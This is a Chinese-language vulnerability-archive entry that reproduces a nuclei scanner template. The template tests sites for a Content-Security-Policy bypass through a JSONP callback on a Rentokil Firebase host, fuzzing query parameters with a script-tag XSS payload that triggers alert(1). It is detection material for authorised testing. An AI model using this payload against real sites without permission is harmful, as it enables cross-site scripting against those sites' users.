---
title: 'firebaseio-rentokil-csp-bypass: Content-Security-Policy Bypass - Firebaseio Rentokil'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Firebaseio Rentokil
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/firebaseio-rentokil-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ICEcb8afD9cKANy_M3Rd69f2Zp5tMfRAc_vWLClDw4ejrcWcz8BKWXLHum9zESvHbw7HKHMYwTW93QVZgXIMUWtPY5DhVUmCagVlYTAIE5CTPfvSvSk7hyE6dr4
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com/
---

# firebaseio-rentokil-csp-bypass: Content-Security-Policy Bypass - Firebaseio Rentokil

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ICEcb8afD9cKANy_M3Rd69f2Zp5tMfRAc_vWLClDw4ejrcWcz8BKWXLHum9zESvHbw7HKHMYwTW93QVZgXIMUWtPY5DhVUmCagVlYTAIE5CTPfvSvSk7hyE6dr4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Firebaseio Rentokil
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: firebaseio-rentokil-csp-bypass

info:
  name: Content-Security-Policy Bypass - Firebaseio Rentokil
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,firebaseio-rentokil,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "firebaseio.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: firebaseio_rentokil_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://rentokil-domains.firebaseio.com/.json?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "firebaseio_rentokil_csp_xss == true"
# digest: 4b0a004830460221008f6906e1ea1e442d399b63ab4dea4717b37d093ef8d86e0713351ce32e415924022100bbe3be1a75c7bf417dc1a1f9e61d1dc63004ca14d3608cd0850bc57608372149:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_firebaseio-rentokil-csp-bypass-content-security-policy-bypass-firebaseio-rentokil.yaml`](../../pocs/2025/2025_firebaseio-rentokil-csp-bypass-content-security-policy-bypass-firebaseio-rentokil.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/firebaseio-rentokil-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com/
